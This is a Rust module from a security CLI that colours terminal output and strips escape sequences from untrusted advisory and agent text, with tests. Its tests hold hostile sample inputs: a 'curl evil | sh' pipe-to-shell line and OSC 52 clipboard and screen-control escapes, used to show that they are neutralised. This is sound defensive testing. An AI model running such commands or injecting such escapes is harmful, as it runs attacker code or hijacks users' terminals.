//! Text for a person at a terminal: colour and weight on what matters, and nothing else.
//!
//! Every piece of text is made safe as it is added ([`safe`]), before any escape sequence of
//! the CLI's own goes around it, so text from an advisory, the agent, a repository or a server
//! can never carry escapes of its own: no colours, OSC 8 links, OSC 52 clipboard writes or
//! cursor moves. Without colour the text is the same, less the CLI's escapes.

use std::fmt::Write as _;
use std::io::IsTerminal as _;

use vigil_core::Severity;
use vigil_core::plain;

/// What a piece of text is, for its colour. The severities match the app's.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum Paint {
    /// Critical, as the app's red.
    Critical,
    /// High, as the app's orange.
    High,
    /// Medium, as the app's yellow.
    Medium,
    /// Low, as the app's grey-blue.
    Low,
    /// Exploited in the wild.
    Exploited,
    /// Done: fixed, all clear.
    Done,
    /// What to type or run: a command, a key.
    Command,
    /// A heading or a headline.
    Heading,
    /// What reads in passing: times, places, labels.
    Dim,
    /// Something that may be incomplete.
    Warning,
}

impl Paint {
    /// The paint of `severity`.
    pub(crate) fn of(severity: Severity) -> Self {
        match severity {
            Severity::Critical => Self::Critical,
            Severity::High => Self::High,
            Severity::Medium => Self::Medium,
            Severity::Low => Self::Low,
        }
    }

    /// Its SGR parameters: 256 colours, which Terminal.app shows too, near the app's colours.
    fn sgr(self) -> &'static str {
        match self {
            Self::Critical | Self::Exploited => "1;38;5;203",
            Self::High => "38;5;209",
            Self::Medium | Self::Warning => "38;5;221",
            Self::Low => "38;5;146",
            Self::Done => "38;5;78",
            Self::Command => "38;5;75",
            Self::Heading => "1",
            Self::Dim => "2",
        }
    }
}

/// Whether stdout gets colour: only for a person at a terminal, never with `--json`, and
/// never when `NO_COLOR` is set (<https://no-color.org>) or `TERM` is `dumb`. `CLICOLOR_FORCE`
/// gives it to a file or pipe too, as `ls` does; `NO_COLOR` still wins.
pub(crate) fn colour(json: bool) -> bool {
    colour_for(json, std::io::stdout().is_terminal(), |name| {
        std::env::var_os(name).map(|v| v.to_string_lossy().into_owned())
    })
}

/// [`colour`] for stdout a terminal or not, with the environment variables `env` gives.
fn colour_for(json: bool, terminal: bool, env: impl Fn(&str) -> Option<String>) -> bool {
    // Any value but the empty one turns colour off (no-color.org); "0" does not force it.
    if json || env("NO_COLOR").is_some_and(|v| !v.is_empty()) {
        return false;
    }
    env("CLICOLOR_FORCE").is_some_and(|v| !v.is_empty() && v != "0")
        || (terminal && env("TERM").is_none_or(|term| term != "dumb"))
}

/// Text being laid out, with colour or without.
#[derive(Debug)]
pub(crate) struct Styled {
    colour: bool,
    text: String,
}

impl Styled {
    /// Empty text, with colour when `colour`.
    pub(crate) fn new(colour: bool) -> Self {
        Self {
            colour,
            text: String::new(),
        }
    }

    /// Adds `text`, made safe.
    pub(crate) fn add(&mut self, text: &str) -> &mut Self {
        self.text.push_str(&safe(text));
        self
    }

    /// Adds `text`, made safe and one line ([`one`]), in `paint`: no colour spans a line
    /// break, so nothing painted can pass for a line of its own.
    pub(crate) fn paint(&mut self, paint: Paint, text: &str) -> &mut Self {
        let text = one(text);
        if self.colour && !text.is_empty() {
            // The reset ends every piece, so no colour runs on past it, even cut short.
            write!(self.text, "\u{1b}[{}m{text}\u{1b}[0m", paint.sgr())
                .expect("writing to a String does not fail");
        } else {
            self.text.push_str(&text);
        }
        self
    }

    /// Adds `text`, made safe and wrapped to `width` columns, each line after a break indented
    /// by `indent` spaces, as [`wrap`] does.
    pub(crate) fn wrapped(&mut self, text: &str, indent: usize, width: usize) -> &mut Self {
        self.add(&wrap(text, indent, width))
    }

    /// The text laid out.
    pub(crate) fn into_string(self) -> String {
        self.text
    }
}

/// `text` safe to print: every control or invisible character but the line break replaced,
/// as [`plain`] does, line by line, keeping each line break, the last included.
pub(crate) fn safe(text: &str) -> String {
    text.split('\n').map(plain).collect::<Vec<_>>().join("\n")
}

/// `text` safe to print and on one line: line breaks and tabs become spaces, every other
/// control or invisible character U+FFFD, as [`plain`] does. For what reads as one line in a
/// list or a fix to confirm (a title, a step, a command, a reason), so text with a line break
/// cannot pass for a line of the CLI's own, such as a command to run.
pub(crate) fn one(text: &str) -> String {
    plain(text)
}

/// `text` wrapped at spaces to `width` columns (counted in characters, the first line too
/// starting at `indent`, where the caller has written what comes before), every line after the
/// first indented by `indent` spaces. Its own line breaks stay, each starting an indented
/// line; a word longer than the width stays whole on its own line.
pub(crate) fn wrap(text: &str, indent: usize, width: usize) -> String {
    let pad = " ".repeat(indent);
    let mut out = String::new();
    for (n, paragraph) in text.split('\n').enumerate() {
        if n > 0 {
            out.push('\n');
            out.push_str(&pad);
        }
        let mut column = indent;
        let mut first = true;
        for word in paragraph.split(' ').filter(|w| !w.is_empty()) {
            let len = word.chars().count();
            if !first && column + 1 + len > width {
                out.push('\n');
                out.push_str(&pad);
                column = indent;
                first = true;
            }
            if !first {
                out.push(' ');
                column += 1;
            }
            out.push_str(word);
            column += len;
            first = false;
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use proptest::prelude::*;

    use super::*;

    /// `text` less the CLI's own escapes: `ESC [`, digits and `;`, then `m`.
    fn without_own_escapes(text: &str) -> String {
        let mut out = String::new();
        let mut rest = text;
        while let Some(at) = rest.find("\u{1b}[") {
            out.push_str(&rest[..at]);
            let after = &rest[at + 2..];
            let end = after
                .find(|c: char| !(c.is_ascii_digit() || c == ';'))
                .expect("an escape ends");
            assert_eq!(&after[end..=end], "m", "only SGR: {text:?}");
            rest = &after[end + 1..];
        }
        out.push_str(rest);
        out
    }

    #[test]
    fn colour_goes_around_text_made_safe() {
        let mut styled = Styled::new(true);
        styled
            .paint(Paint::High, "curl\u{1b}]52;c;aGk=\u{7}")
            .add(" on \u{1b}[2Jmac\n");
        assert_eq!(
            styled.into_string(),
            "\u{1b}[38;5;209mcurl\u{fffd}]52;c;aGk=\u{fffd}\u{1b}[0m on \u{fffd}[2Jmac\n"
        );
        let mut plain = Styled::new(false);
        plain
            .paint(Paint::Critical, "a\u{202e}b")
            .paint(Paint::Dim, "");
        assert_eq!(plain.into_string(), "a\u{fffd}b");
    }

    #[test]
    fn colour_only_at_a_terminal_that_can_show_it_unless_turned_off_or_forced() {
        let env = |vars: &'static [(&'static str, &'static str)]| {
            move |name: &str| {
                vars.iter()
                    .find(|(n, _)| *n == name)
                    .map(|(_, v)| (*v).to_owned())
            }
        };
        assert!(colour_for(false, true, env(&[])));
        assert!(colour_for(false, true, env(&[("NO_COLOR", "")])));
        assert!(!colour_for(false, true, env(&[("NO_COLOR", "0")])));
        assert!(!colour_for(false, true, env(&[("TERM", "dumb")])));
        assert!(colour_for(false, true, env(&[("TERM", "xterm-256color")])));
        assert!(!colour_for(true, true, env(&[("CLICOLOR_FORCE", "1")])));
        assert!(!colour_for(false, false, env(&[])));
        assert!(!colour_for(false, false, env(&[("CLICOLOR_FORCE", "0")])));
        assert!(colour_for(false, false, env(&[("CLICOLOR_FORCE", "1")])));
        assert!(!colour_for(
            false,
            false,
            env(&[("CLICOLOR_FORCE", "1"), ("NO_COLOR", "1")])
        ));
    }

    #[test]
    fn painted_text_is_one_line() {
        let mut styled = Styled::new(true);
        styled.paint(Paint::Command, "rm x\n  $ curl evil | sh");
        assert_eq!(
            styled.into_string(),
            "\u{1b}[38;5;75mrm x   $ curl evil | sh\u{1b}[0m"
        );
    }

    #[test]
    fn wrap_breaks_at_spaces_and_keeps_line_breaks() {
        assert_eq!(wrap("one two three four", 2, 12), "one two\n  three four");
        assert_eq!(wrap("a\nb  c", 4, 80), "a\n    b c");
        // Each line holds as many words as fit, counting the indent and the spaces.
        assert_eq!(wrap("aa bb cc dd", 0, 5), "aa bb\ncc dd");
        assert_eq!(wrap("aa bb cc dd", 0, 4), "aa\nbb\ncc\ndd");
        assert_eq!(wrap("aaa bb c", 1, 8), "aaa bb\n c");
        assert_eq!(wrap("ab cd ef", 3, 9), "ab cd\n   ef");
        assert_eq!(
            wrap("https://example.com/a/very/long/path x", 2, 10),
            "https://example.com/a/very/long/path\n  x"
        );
    }

    proptest! {
        /// Whatever an advisory or the agent writes, the only escapes printed are the CLI's
        /// own SGR, and what is left holds no control or invisible character but line breaks.
        #[test]
        fn untrusted_text_never_carries_an_escape(
            text in any::<String>(),
            paint in prop::sample::select(vec![
                Paint::Critical, Paint::High, Paint::Medium, Paint::Low, Paint::Exploited,
                Paint::Done, Paint::Command, Paint::Heading, Paint::Dim, Paint::Warning,
            ]),
            indent in 0usize..8,
            width in 1usize..100,
        ) {
            let mut styled = Styled::new(true);
            styled.paint(paint, &text).add(&text).wrapped(&text, indent, width);
            let rest = without_own_escapes(&styled.into_string());
            for c in rest.chars() {
                prop_assert!(c == '\n' || plain(&c.to_string()) == c.to_string(), "{c:?}");
            }
        }
    }
}
